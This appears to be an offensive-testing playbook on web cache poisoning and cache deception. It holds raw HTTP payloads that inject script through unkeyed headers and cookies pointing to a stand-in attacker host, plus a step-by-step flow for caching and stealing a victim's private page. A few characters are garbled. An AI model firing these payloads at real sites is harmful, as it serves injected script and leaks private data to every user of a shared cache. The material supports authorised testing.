# Web Cache Poisoning & Cache Deception

## Trigger
Load when target uses a CDN, has caching headers, or responds differently to unkeyed headers.

## Concept
- **Cache Poisoning**: Inject malicious content into shared cache ‒ served to all users
- **Cache Deception**: Trick cache into storing private data v( retrieve it as attacker

## Phase 1 - Cache Identification
```bash
# Headers indicating caching
X-Cache: HIT / MISS
CF-Cache-Status: HIT (Cloudflare)
X-Varnish: <id>
Age: <seconds>  # Non-zero = cached
```

## Phase 2 - Unkeyed Header Discovery
```
X-Forwarded-Host: attacker.com
X-Host: attacker.com
X-Forwarded-For: attacker.com
X-Original-URL: /admin
X-Rewrite-URL: /admin
Forwarded: host=attacker.com
```

## Phase 3 - Cache Poisoning Attacks

### Host Header Injection
```http
GET / HTTP/1.1
Host: victim.com
X-Forwarded-Host: attacker.com"><script>alert(1)</script>
```

### Redirect Poisoning
```http
GET / HTTP/1.1
Host: victim.com
X-Forwarded-Host: attacker.com
```

### Fat GET / Parameter Cloaking
```http
GET /?param=legitimate HTTP /1.1
Content-Type: application/x-www-form-urlencoded
param=injected_value
```

### Unkeyed Cookie Poisoning
```http
GET / HTTP/1.1
Cookie: session=legit; language=en"><script>alert(1)</script>
```

## Phase 4 - Web Cache Deception
```
# Attack flow:
# 1. Attacker visits: https://victim.com/account/profile/pwned.css
# 2. Victim navigates to same URL
# 3. Victim's private data cached
# 4. Attacker fetches URL - gets victim's data
```

## Tools
```bash
# Param Miner (Burp Extension) - discovers unkeyed params/headers
wcvs -u https://target.com -hw X-Forwarded-Host

# Use cache buster param to avoid polluting real cache
GET /?cb=12345 HTTP/1.1
```

## Severity Matrix
| Scenario | Severity |
|---|---|
| Poison homepage with XSS - all users | Critical |
| Poison static JS file | Critical |
| Cache deception leaking PII | High~Critical |
| Redirect poisoning to phishing | High |
| Single-user cache poisoning | Medium |
